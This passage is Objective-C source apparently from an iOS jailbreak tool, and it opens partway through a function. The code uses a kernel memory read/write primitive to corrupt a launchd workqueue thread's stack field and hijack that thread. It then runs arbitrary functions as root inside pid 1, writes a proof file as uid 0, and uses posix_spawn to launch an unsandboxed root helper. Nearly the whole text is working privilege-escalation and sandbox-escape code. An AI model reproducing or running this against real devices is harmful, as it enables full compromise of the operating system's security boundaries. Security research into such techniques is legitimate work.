    uint64_t fm = TerminusRCSessionCall(s, fchmodFn,
        (uint64_t[]){ fd, 0644 }, 2, NULL, 0, 5000, &clean);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload fchmod ret=0x%llx clean=%d", fm, clean]);
    if (!clean || fm != 0) {
        BOOL c2 = NO;
        TerminusRCSessionCall(s, closeFn, (uint64_t[]){ fd }, 1, NULL, 0, 3000, &c2);
        *detail = [NSString stringWithFormat:@"fchmod ret=0x%llx clean=%d", fm, clean];
        return NO;
    }
    uint64_t wr = TerminusRCSessionCall(s, writeFn,
        (uint64_t[]){ fd, buf + msgOff, (uint64_t)msgLen }, 3, NULL, 0, 5000, &clean);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload write ret=0x%llx want=0x%zx clean=%d", wr, msgLen, clean]);
    if (!clean || wr != (uint64_t)msgLen) {
        BOOL c2 = NO;
        TerminusRCSessionCall(s, closeFn, (uint64_t[]){ fd }, 1, NULL, 0, 3000, &c2);
        *detail = [NSString stringWithFormat:@"write ret=0x%llx clean=%d", wr, clean];
        return NO;
    }
    uint64_t cl = TerminusRCSessionCall(s, closeFn,
        (uint64_t[]){ fd }, 1, NULL, 0, 5000, &clean);
    TerminusProgress([NSString stringWithFormat:@"APP rc payload close ret=0x%llx clean=%d", cl, clean]);

    // Re-open and read the file inside launchd and compare the bytes, so the
    // proof does not depend only on the sandboxed app's view of the file.
    uint64_t rfd = TerminusRCSessionCall(s, openFn,
        (uint64_t[]){ buf, 0 }, 2, NULL, 0, 5000, &clean);
    uint64_t rn = 0;
    uint64_t rcmp = ~0ULL;
    if (clean && (int64_t)rfd >= 0) {
        rn = TerminusRCSessionCall(s, readFn,
            (uint64_t[]){ rfd, buf + 0x200, 0x40 }, 3, NULL, 0, 5000, &clean);
        if (clean && rn == (uint64_t)msgLen) {
            rcmp = TerminusRCSessionCall(s, memcmpFn,
                (uint64_t[]){ buf + 0x200, buf + msgOff, (uint64_t)msgLen }, 3,
                NULL, 0, 5000, &clean);
        }
        BOOL rcClean = NO;
        TerminusRCSessionCall(s, closeFn, (uint64_t[]){ rfd }, 1, NULL, 0, 3000, &rcClean);
    }
    BOOL launchdReadOK = clean && (int64_t)rfd >= 0 &&
        rn == (uint64_t)msgLen && rcmp == 0;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload launchd readback fd=0x%llx n=0x%llx cmp=0x%llx ok=%d clean=%d",
        rfd, rn, rcmp, launchdReadOK, clean]);

    NSError *attrErr = nil;
    NSError *readErr = nil;
    NSDictionary *attrs = [[NSFileManager defaultManager]
        attributesOfItemAtPath:proofPath error:&attrErr];
    unsigned int owner = [attrs[NSFileOwnerAccountID] unsignedIntValue];
    unsigned int mode = [attrs[NSFilePosixPermissions] unsignedIntValue];
    unsigned long long fsize = [attrs[NSFileSize] unsignedLongLongValue];
    NSString *proof = attrs ? [NSString stringWithContentsOfFile:proofPath
        encoding:NSUTF8StringEncoding error:&readErr] : nil;
    NSString *flat = proof ? [proof stringByReplacingOccurrencesOfString:@"\n" withString:@" | "] : @"";
    if (flat.length > 160) flat = [flat substringToIndex:160];
    NSString *want = [NSString stringWithUTF8String:msg];
    BOOL contentOK = proof.length > 0 && proof.length == msgLen && [proof isEqualToString:want];
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload proof owner=%u mode=0%o size=%llu attrs=%d attrErr=%ld "
         "readErr=%ld len=%lu match=%d content=%@",
        owner, mode, fsize, attrs != nil, (long)attrErr.code,
        (long)readErr.code, (unsigned long)proof.length, contentOK, flat]);
    BOOL proofOK = launchdReadOK && attrs != nil && owner == 0 &&
        (contentOK || (readErr != nil && fsize == (unsigned long long)msgLen));
    if (!proofOK) {
        *detail = [NSString stringWithFormat:
            @"proof check failed owner=%u mode=0%o size=%llu launchdRead=%d "
             "content=%d attrErr=%ld readErr=%ld",
            owner, mode, fsize, launchdReadOK, contentOK,
            (long)attrErr.code, (long)readErr.code];
        return NO;
    }
    *detail = [NSString stringWithFormat:
        @"launchd RemoteCall wrote Documents/t.txt as uid 0 (owner=%u, mode=0%o, "
         @"%llu bytes; launchd readback=%d; uid=0 euid=0 gid=%llu)",
        owner, mode, fsize, launchdReadOK, gid];
    return YES;
}

typedef BOOL (^TerminusRCPayloadBlock)(TerminusRCSession *s, NSString **detail);

static BOOL TerminusRCRunLaunchdWithPayload(uint64_t launchdProc, uint64_t launchdTask,
                                            TerminusRCPayloadBlock payload, NSString **detail)
{
    TerminusProgress(@"APP rc launchd begin");
    *detail = @"";
    uint32_t lpid = 0;
    BOOL havePid = launchdProc &&
        TerminusCheckedRead(launchdProc + koffsetof(proc, pid), &lpid, 4);
    uint64_t getpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    TerminusProgress([NSString stringWithFormat:
        @"APP rc launchd pid=%u havePid=%d task=0x%llx getpid=0x%llx",
        lpid, havePid, launchdTask, getpidFn]);
    if (!launchdTask || !havePid || lpid != 1 || !getpidFn) {
        *detail = @"bad launchd task or symbols";
        return NO;
    }

    // Every round scans launchd's thread list again so a recycled worker thread
    // is never patched from a stale entry.
    const int maxAttempts = 6;
    int attempt = 0;
    NSString *lastWhy = nil;
    for (int round = 0; round < 3 && attempt < maxAttempts; round++) {
        if (round) {
            TerminusProgress([NSString stringWithFormat:@"APP rc launchd rescan round=%d", round]);
            usleep(150000);
        }
        uint64_t threads[8] = {0};
        int n = TerminusRCTaskThreads(launchdTask, threads, 8);
        int candIdx[8];
        int nCand = 0;
        uint64_t cTro[8] = {0}, cAddr[8] = {0}, cField[8] = {0}, cStack[8] = {0};
        uint64_t cOff[8] = {0};
        TerminusSavedState64 cState[8];
        for (int i = 0; i < n; i++) {
            uint64_t t = threads[i];
            uint64_t tro = t ? TerminusRCTroOf(t) : 0;
            uint64_t ssAddr = 0;
            TerminusSavedState64 ss;
            memset(&ss, 0, sizeof(ss));
            NSString *why = nil;
            BOOL ssOK = t ? TerminusRCSavedStateRead(t, &ssAddr, &ss, &why) : NO;
            uint64_t field = 0, stack = 0, fieldOff = 0;
            BOOL wq = (t && tro && ssOK) ?
                TerminusRCWorkqProbe(t, &ss, &field, &stack, &fieldOff) : NO;
            TerminusProgress([NSString stringWithFormat:
                @"APP rc lthread n=%d t=0x%llx tro=0x%llx state=%d addr=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx x0=0x%llx x1=0x%llx x2=0x%llx x3=0x%llx x16=0x%llx cpsr=0x%x wq=%d field=0x%llx stack=0x%llx",
                i, t, tro, ssOK, ssAddr, ss.pc, ss.lr, ss.sp, ss.x[0], ss.x[1], ss.x[2],
                ss.x[3], ss.x[16], ss.cpsr, wq, field, stack]);
            if (wq && nCand < 8) {
                candIdx[nCand] = i;
                cTro[nCand] = tro;
                cAddr[nCand] = ssAddr;
                cField[nCand] = field;
                cStack[nCand] = stack;
                cOff[nCand] = fieldOff;
                cState[nCand] = ss;
                nCand++;
            }
        }
        TerminusProgress([NSString stringWithFormat:
            @"APP rc launchd round=%d threads=%d workq=%d", round, n, nCand]);
        if (nCand == 0) continue;

        for (int a = 0; a < nCand && attempt < maxAttempts; a++) {
            int idx = candIdx[a];
            uint64_t t = threads[idx];
            uint64_t tro = cTro[a];
            uint64_t field = cField[a];
            uint64_t stack = cStack[a];
            uint64_t off = cOff[a];
            uint64_t ssAddr = cAddr[a];
            TerminusSavedState64 ss = cState[a];
            TerminusProgress([NSString stringWithFormat:
                @"APP rc launchd attempt=%d round=%d idx=%d t=0x%llx tro=0x%llx off=0x%llx field=0x%llx stack=0x%llx",
                attempt, round, idx, t, tro, off, field, stack]);

            gTerminusRCStackField = 0;
            gTerminusRCStackOrig = 0;
            gTerminusRCStackRestored = YES;

            TerminusRCWakeArmBlock arm = ^BOOL{
                if (TerminusRCTroOf(t) != tro) {
                    TerminusProgress(@"APP rc arm stale tro");
                    return NO;
                }
                if (TerminusRCRead64(t + off) != field) {
                    TerminusProgress(@"APP rc arm stale wait event");
                    return NO;
                }
                if (TerminusRCRead64(field) != stack) {
                    TerminusProgress(@"APP rc arm stack address changed");
                    return NO;
                }
                TerminusSavedState64 now;
                memset(&now, 0, sizeof(now));
                if (!TerminusRCRead(ssAddr, &now, sizeof(now)) || (now.flavor & 0xffff) != 0x15 ||
                    now.pc != ss.pc || now.sp != ss.sp || now.x[16] != TRC_WORKQ_SYSCALL_CODE) {
                    TerminusProgress(@"APP rc arm stale saved state");
                    return NO;
                }
                uint64_t bad = TRC_WORKQ_BAD_STACKADDR;
                int r = krw_kwritebuf(field, &bad, 8);
                uint64_t back = TerminusRCRead64(field);
                BOOL ok = (r == 0) && (back == bad);
                TerminusProgress([NSString stringWithFormat:
                    @"APP rc arm stack write r=%d back=0x%llx ok=%d", r, back, ok]);
                if (!ok) return NO;
                gTerminusRCStackField = field;
                gTerminusRCStackOrig = stack;
                gTerminusRCStackRestored = NO;
                return YES;
            };
            TerminusRCWakeBlock disarm = ^{
                if (!gTerminusRCStackField) return;
                uint64_t back = 0;
                BOOL ok = TerminusRCWrite64Check(gTerminusRCStackField, gTerminusRCStackOrig, &back);
                TerminusProgress([NSString stringWithFormat:
                    @"APP rc disarm stack restore back=0x%llx ok=%d", back, ok]);
                if (ok) gTerminusRCStackRestored = YES;
            };
            TerminusRCWakeBlock wake = ^{
                TerminusRCStartWakeThreads();
            };

            TerminusRCSession s;
            memset(&s, 0, sizeof(s));
            NSString *why = nil;
            BOOL began = TerminusRCSessionBeginEx(&s, t, tro, launchdTask, getpidFn,
                ssAddr, &ss, YES, arm, disarm, wake, 2000, &why);
            if (!began) {
                TerminusProgress([NSString stringWithFormat:
                    @"APP rc launchd attempt=%d begin failed: %@", attempt, why ?: @""]);
                if (!gTerminusRCStackRestored) disarm();
                __atomic_store_n(&gTerminusRCWakeStop, 1, __ATOMIC_SEQ_CST);
                TerminusRCRestoreJop(&s);
                TerminusRCDropSessionPort(&s);
                lastWhy = why;
                attempt++;
                usleep(150000);
                continue;
            }

            uint64_t pidSeen = s.pending.state.x[0];
            TerminusProgress([NSString stringWithFormat:
                @"APP rc launchd attempt=%d entry pid=0x%llx pc=0x%llx",
                attempt, pidSeen, s.pending.state.pc]);
            BOOL ok = NO;
            if (pidSeen == 1) {
                TerminusProgress(@"APP rc launchd entered pid=1 context");
                ok = payload ? payload(&s, detail) : NO;
            } else {
                if (detail) *detail = [NSString stringWithFormat:@"entry pid mismatch 0x%llx idx=%d", pidSeen, idx];
            }
            __atomic_store_n(&gTerminusRCWakeStop, 1, __ATOMIC_SEQ_CST);
            disarm();
            TerminusRCSessionStop(&s);
            // The worker re-enters workq_kernreturn; if it returns an error
            // instead of parking it faults at 0x401.  Send it back once or twice.
            if (s.resumeCustom) {
                int retries = 0;
                TerminusExceptionMessage retExc;
                while (TerminusRCWaitException(s.exPort, &retExc, 500)) {
                    TerminusProgress([NSString stringWithFormat:
                        @"APP rc launchd worker returned exc=%u pc=0x%llx x0=0x%llx retry=%d",
                        retExc.exception, retExc.state.pc, retExc.state.x[0], retries]);
                    if ((retExc.state.pc & 0xFFFFFFFFFFULL) != TRC_FAKE_LR || retries >= 2) {
                        TerminusProgress(@"APP rc launchd worker left faulting (no reply)");
                        break;
                    }
                    TerminusThreadState again = s.resumeState;
                    if (!TerminusRCClearInMachException(s.thread)) break;
                    TerminusRCReplyRaw(&retExc, &again);
                    retries++;
                }
            }
            TerminusRCRestoreJop(&s);
            TerminusRCDropSessionPort(&s);
            usleep(150000);
            TerminusProgress([NSString stringWithFormat:@"APP rc launchd payload %@", ok ? @"PASS" : @"FAIL"]);
            if (ok) return YES;
            lastWhy = *detail;
            attempt++;
            continue;
        }
    }
    if (lastWhy.length && (!*detail || !(*detail).length)) *detail = lastWhy;
    if (!*detail || !(*detail).length) *detail = @"no launchd workqueue thread accepted the entry";
    return NO;
}

static BOOL TerminusRCRunLaunchd(uint64_t launchdProc, uint64_t launchdTask, NSString **detail)
{
    TerminusRCPayloadBlock payload = ^BOOL(TerminusRCSession *s, NSString **why) {
        return TerminusRCLaunchdPayload(s, why);
    };
    return TerminusRCRunLaunchdWithPayload(launchdProc, launchdTask, payload, detail);
}

static size_t TerminusRCTablePutString(char *table, size_t capacity, size_t *offset, const char *string)
{
    if (!string) return (size_t)-1;
    size_t start = (*offset + 7) & ~(size_t)7;
    size_t needed = strlen(string) + 1;
    if (start + needed > capacity) return (size_t)-1;
    memcpy(table + start, string, needed);
    *offset = start + needed;
    return start;
}

static size_t TerminusRCTablePutWords(char *table, size_t capacity, size_t *offset,
                                      const uint64_t *words, size_t count)
{
    size_t start = (*offset + 7) & ~(size_t)7;
    if (start + count * sizeof(uint64_t) > capacity) return (size_t)-1;
    memcpy(table + start, words, count * sizeof(uint64_t));
    *offset = start + count * sizeof(uint64_t);
    return start;
}

// Runs inside launchd (pid 1, uid 0): posix_spawn(helperPath, [helperPath, command, configPath]).
// The child is a root, unsandboxed process that does the filesystem setup.
static BOOL TerminusRCLaunchdSpawnPayload(TerminusRCSession *s, NSString *helperPath,
                                          NSString *command, NSString *configPath,
                                          int *pidOut, NSString **detail)
{
    uint64_t getuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getuid");
    uint64_t geteuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "geteuid");
    uint64_t getgidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getgid");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t posixSpawnFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "posix_spawn");
    if (!getuidFn || !geteuidFn || !getgidFn || !mallocFn || !setjmpFn || !posixSpawnFn) {
        *detail = @"spawn payload dlsym failed";
        return NO;
    }

    BOOL clean = NO;
    uint64_t uid = TerminusRCSessionCall(s, getuidFn, NULL, 0, NULL, 0, 4000, &clean);
    BOOL uidClean = clean;
    uint64_t euid = clean ? TerminusRCSessionCall(s, geteuidFn, NULL, 0, NULL, 0, 4000, &clean) : 0;
    BOOL euidClean = clean;
    uint64_t gid = clean ? TerminusRCSessionCall(s, getgidFn, NULL, 0, NULL, 0, 4000, &clean) : 0;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc spawn creds uid=0x%llx euid=0x%llx gid=0x%llx clean=%d/%d/%d",
        uid, euid, gid, uidClean, euidClean, clean]);
    if (!uidClean || !euidClean || !clean || uid != 0 || euid != 0) {
        *detail = [NSString stringWithFormat:@"launchd creds not root uid=0x%llx euid=0x%llx", uid, euid];
        return NO;
    }

    uint64_t buf = TerminusRCSessionCall(s, mallocFn, (uint64_t[]){0x800}, 1, NULL, 0, 5000, &clean);
    TerminusProgress([NSString stringWithFormat:@"APP rc spawn malloc=0x%llx clean=%d", buf, clean]);
    if (!clean || !buf || (buf >> 48) != 0xffff) {
        *detail = [NSString stringWithFormat:@"remote malloc failed buf=0x%llx clean=%d", buf, clean];
        return NO;
    }

    const char *helperC = helperPath.fileSystemRepresentation;
    const char *commandC = command.UTF8String;
    const char *configC = configPath.fileSystemRepresentation;
    const char *pathEnv = "PATH=/var/jb/usr/bin:/var/jb/usr/sbin:/var/jb/bin:/var/jb/sbin:/usr/bin:/usr/sbin:/bin:/sbin";
    const char *homeEnv = "HOME=/var/root";
    char table[0x600];
    memset(table, 0, sizeof(table));
    size_t length = 0;
    size_t helperOff = TerminusRCTablePutString(table, sizeof(table), &length, helperC);
    size_t commandOff = TerminusRCTablePutString(table, sizeof(table), &length, commandC);
    size_t configOff = TerminusRCTablePutString(table, sizeof(table), &length, configC);
    size_t pathEnvOff = TerminusRCTablePutString(table, sizeof(table), &length, pathEnv);
    size_t homeEnvOff = TerminusRCTablePutString(table, sizeof(table), &length, homeEnv);
    if (helperOff == (size_t)-1 || commandOff == (size_t)-1 || configOff == (size_t)-1 ||
        pathEnvOff == (size_t)-1 || homeEnvOff == (size_t)-1) {
        *detail = @"spawn table overflow (strings)";
        return NO;
    }
    uint64_t argvWords[4] = { buf + helperOff, buf + commandOff, buf + configOff, 0 };
    size_t argvOff = TerminusRCTablePutWords(table, sizeof(table), &length, argvWords, 4);
    uint64_t envpWords[3] = { buf + pathEnvOff, buf + homeEnvOff, 0 };
    size_t envpOff = TerminusRCTablePutWords(table, sizeof(table), &length, envpWords, 3);
    uint64_t zeroPid[1] = { 0 };
    size_t pidOff = TerminusRCTablePutWords(table, sizeof(table), &length, zeroPid, 1);
    if (argvOff == (size_t)-1 || envpOff == (size_t)-1 || pidOff == (size_t)-1) {
        *detail = @"spawn table overflow (vectors)";
        return NO;
    }

    int spills = (int)((length + TRC_SPILL_BYTES - 1) / TRC_SPILL_BYTES);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc spawn table len=%zu spills=%d helperOff=%zu commandOff=%zu configOff=%zu argvOff=%zu envpOff=%zu pidOff=%zu",
        length, spills, helperOff, commandOff, configOff, argvOff, envpOff, pidOff]);
    if (spills < 1 || spills > 12) {
        *detail = @"bad spill count";
        return NO;
    }
    for (int i = 0; i < spills; i++) {
        uint64_t data[10] = {0};
        size_t chunk = length - (size_t)i * TRC_SPILL_BYTES;
        if (chunk > TRC_SPILL_BYTES) chunk = TRC_SPILL_BYTES;
        memcpy(data, table + (size_t)i * TRC_SPILL_BYTES, chunk);
        uint64_t ret = TerminusRCSessionCall(s, setjmpFn,
            (uint64_t[]){ buf + (uint64_t)i * TRC_SPILL_STRIDE }, 1,
            data, 10, 5000, &clean);
        TerminusProgress([NSString stringWithFormat:@"APP rc spawn setjmp[%d] ret=0x%llx clean=%d", i, ret, clean]);
        if (!clean) {
            *detail = [NSString stringWithFormat:@"setjmp call %d failed", i];
            return NO;
        }
    }

    uint64_t spawnRet = TerminusRCSessionCall(s, posixSpawnFn,
        (uint64_t[]){ buf + pidOff, buf + helperOff, 0, 0, buf + argvOff, buf + envpOff }, 6,
        NULL, 0, 15000, &clean);
    uint64_t childPid = TerminusRCRead64(buf + pidOff);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc spawn posix_spawn ret=0x%llx clean=%d childPid=0x%llx", spawnRet, clean, childPid]);
    if (!clean || spawnRet != 0) {
        *detail = [NSString stringWithFormat:@"posix_spawn ret=0x%llx clean=%d", spawnRet, clean];
        return NO;
    }
    if (pidOut) *pidOut = (int)childPid;
    *detail = [NSString stringWithFormat:@"launchd spawned %@ (pid=%llu)", helperPath.lastPathComponent, childPid];
    return YES;
}

static BOOL TerminusRCSpawnRootHelper(NSString *helperPath, NSString *command, NSString *configPath,
                                      int *pidOut, NSString **detail)
{
    TerminusProgress(@"APP rc spawn root helper begin");
    *detail = @"";
    if (pidOut) *pidOut = -1;
    uint64_t launchdProc = proc_find(1);
    uint64_t launchdTask = launchdProc ? proc_task(launchdProc) : 0;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc spawn helper launchd proc=0x%llx task=0x%llx path=%@", launchdProc, launchdTask, helperPath]);
    if (!launchdProc || !launchdTask) {
        *detail = @"cannot resolve launchd proc or task";
        return NO;
    }
    __block int pid = -1;
    TerminusRCPayloadBlock payload = ^BOOL(TerminusRCSession *s, NSString **why) {
        return TerminusRCLaunchdSpawnPayload(s, helperPath, command, configPath, &pid, why);
    };
    NSString *why = nil;
    BOOL ok = TerminusRCRunLaunchdWithPayload(launchdProc, launchdTask, payload, &why);
    if (pidOut) *pidOut = pid;
    *detail = why.length ? why : (ok ? @"ok" : @"unknown");
    TerminusProgress([NSString stringWithFormat:@"APP rc spawn root helper %@ pid=%d detail=%@", ok ? @"PASS" : @"FAIL", pid, *detail]);
    return ok;
}

static BOOL TerminusRunWritableRemoteCall(uint64_t launchdProc, uint64_t launchdTask, NSString **detail)
{
    NSString *why = nil;
    if (!TerminusRCRunSelfTest(&why)) {
        *detail = [NSString stringWithFormat:@"selftest failed: %@", why ?: @"unknown"];
        return NO;
    }
    if (!TerminusRCRunLaunchd(launchdProc, launchdTask, &why)) {
        *detail = [NSString stringWithFormat:@"launchd RemoteCall failed: %@", why ?: @"unknown"];
        return NO;
    }
    *detail = why.length ? why : @"ok";
    return YES;
}

#endif /* DOTERMINUS_REMOTE_CALL_H */
